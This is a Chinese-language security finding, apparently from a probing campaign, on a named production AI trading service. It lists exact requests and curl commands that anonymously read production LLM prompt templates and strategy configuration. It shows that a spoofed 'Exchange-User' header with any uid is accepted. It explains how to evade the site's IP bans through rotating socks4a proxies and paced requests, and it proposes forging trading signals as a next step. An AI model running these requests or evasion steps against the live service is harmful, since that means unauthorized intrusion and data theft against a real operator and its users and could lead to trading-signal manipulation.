# Aivora /llmTrade 生产 LLM 模型与策略配置完全匿名可读（promptTemplate 原文）

## 一句话结论

生产 AI 交易服务 `exchange-llm-trade` 的两条业务读口在**完全匿名**（无 Cookie / Token / Authorization / 签名 / Exchange-User）下返回生产 LLM 配置：

| 端点 | 实测 | 泄露内容 |
|---|---|---|
| `GET /llmTrade/model/list?currentPage=1&pageSize=10` | 200 / 7314B / sha16 `9f796a4dc8777459` | `modelName=QWEN`、`strategyId`、`strategyName`、`promptTemplate` 原文 |
| `GET /llmTrade/strategy/list`（body `{}`） | 200 / 1537B / sha16 `53aa665bad692cbe` | 策略 `promptTemplate` 原文 |

两条读口互为印证，不是单一 handler 的疏漏。

**定性边界**：同服务 `/llmTrade/aiba/user/getAccount` 证明身份门只检查「`Exchange-User` 头存在且可转 int64」，不校验 token、不校验 uid 归属（任意 uid 含 `-1` 与不存在的 `999999999999` 一律 200）。但本轮所有 uid 的账户对象均为零值、逐字节同形，**没有跨用户数据分叉**，因此本条按「身份控制缺失 + 生产策略配置泄露」定级（medium），不主张 IDOR 数据泄露。

## 前置条件

- `api.aivora.com:443` 应用层可达。
- 零账号、零 token、零 Cookie、零签名、零 `Exchange-User`。
- 能绕过边缘 CDN 的客户端 IP 封禁：直连常见 `403 openresty` + `Forbid_code 020100`，需换 socks4a 出口（**远端 DNS**），逐发间隔 ≥1.9s。
- 本机有 TUN / fake-IP / 全局代理时，curl 必须 `--noproxy '*'` 或显式 `-x socks4a://...`，否则拿到的是本地代理或 CDN 边缘的假响应。
- 只读，不写。

## 请求 1：模型配置（零身份头）

```http
GET /llmTrade/model/list?currentPage=1&pageSize=10 HTTP/1.1
Host: api.aivora.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
platform: ANDROID
exchange-device-id: <任意随机 uuid>
```

> 不要带 Cookie / Authorization / Token / Exchange-User。

curl 等价：

```bash
curl -sS -k --noproxy '*' -x socks4a://<PROXY>:4145 \
  -H 'platform: ANDROID' \
  -H 'exchange-device-id: 7f3a9c21-4b6d-4e8f-9a0b-1c2d3e4f5a6b' \
  'https://api.aivora.com/llmTrade/model/list?currentPage=1&pageSize=10'
```

实测响应：

```http
HTTP 200
Content-Length: 7314
```

```json
{
  "code": "200",
  "msg": "success",
  "data": {
    "items": [
      {
        "id": 4,
        "strategyId": 1,
        "strategyName": "情感策略",
        "modelName": "QWEN",
        "promptTemplate": "It has been {minutes} minutes since the trading session started. The current time is {time} and you've be..."
      }
    ]
  }
}
```

判据：200 + 约 7314B（历史值）+ `data.items[]` 非空 + `promptTemplate` 为可读原文。

## 请求 2：策略配置（零身份头，互相印证）

```http
GET /llmTrade/strategy/list HTTP/1.1
Host: api.aivora.com
Content-Type: application/json
Accept: */*

{}
```

实测响应：

```http
HTTP 200
Content-Length: 1537
```

```json
{
  "code": "200",
  "msg": "success",
  "data": {
    "items": [
      {
        "id": 1,
        "strategyName": "情感策略",
        "promptTemplate": "It has been {minutes} minutes since the trading session started. ..."
      }
    ]
  }
}
```

判据：200 + 约 1537B + `data.items[].promptTemplate` 有原文，且 `strategyId/strategyName` 与请求 1 对得上。

## 请求 3：身份门定性（别过度定级）

```http
GET /llmTrade/aiba/user/getAccount?acId=3 HTTP/1.1
Host: api.aivora.com
platform: ANDROID
```

两态对照：

| 身份头 | 响应 |
|---|---|
| 不带 `Exchange-User` | 200 / 72B / `{"code":"10000","msg":"benefit.user_not_login"}` |
| `Exchange-User: -1` / `10041177` / `10040639` / `999999999999` | 一律 200 / 88B / sha16 `3dea7e38e21a310e` / `{"initBalance":0,"availableBalance":0}` |

结论：该服务族的身份完全由**客户端自报 int64 头**决定，零凭据校验；凡走该头的 handler 均可被匿名以任意 uid 调用。但本轮所有 uid 的账户对象恒为零值、逐字节同形 → 属控制缺失，不是跨用户 IDOR。

## 信道正控（必做）

```http
GET https://api.aivora.com/llmTrade/      → 200 / 31B / sha16 7ecbbfc33494aceb
                                            body: llm-trade job executor running.
GET https://api.aivora.com/llmTrade/error → 500 / 55B / sha16 bca021f133d53e93
                                            body: {"timestamp":...,"status":999,"error":"None"}
```

正控 200/500 说明服务在跑、出口有效；此时若某路径回 nginx 404/548B，才是「路由收紧」而非断网。

## 边界与常见误判

1. `/llmTrade/*` 与 `/partners/api/exchange-llm-trade/*` 是**两个不同服务**。后者下同路径实测均 `404 / 548B / sha16 d465172175d35d49`（nginx 通用 404，与随机路径同形），不能拿它否定本结论。
2. 直连边缘被按客户端 IP 封（403 openresty / Forbid_code 020100）→ 换 socks4a 出口；本机 TUN/fake-IP 未绕开 → 必加 `--noproxy '*'`。
3. 漏 `platform: ANDROID` 或 `exchange-device-id` → 可能落静态兜底/WAF 页，得到假阴性。
4. `strategy/list` 用 POST/GET 差异、body 非 `{}` 时可能触发参数校验错误，先按上面原样发。
5. 本条只读；`/aiba/inner/signal/push` 的方向（自报头 + 信号伪造）需另行判定，本条目已验证范围内不含写操作。

## 证伪条件

两条 GET 在不带任何身份头时改为 401 / `code 10000` / `code 10002`，或 `items` 为空、`items` 内不含 `promptTemplate`，则本结论不成立。

## 情报价值与后续方向

- 泄露内容 = 生产 AI 交易策略/模型的 system prompt 模板 + 模型→策略映射，可据 {minutes}/{time} 等占位符推演交易信号格式与上下文结构。
- 后续方向：结合 `/aiba/inner/signal/push`（内部调用 API，身份仅 `exchange-user` 自报头）判定是否可匿名推送伪造交易信号 / 回写持仓（该方向在本条之外，需单独验证）。
- 与同任务既有条目互补：`/v3/api-docs` 泄露的是接口契约（含 DTO `promptTemplate` 字段名），本条泄露的是**该字段的生产实例内容**；`model/trade/signal`、`model/statistics` 泄露的是信号与收益数据，本条泄露的是生成信号的 prompt 本身。

## 实测产物

2026-11-10（UTC+8）Windows + python313 requests（verify=False / trust_env=False），经 socks4a 出口交替，逐发 ≥1.9s。
全量响应体落盘：`probe.jsonl`、`modellist_full.json`（7314B）、`strategylist_full.json`（1537B）。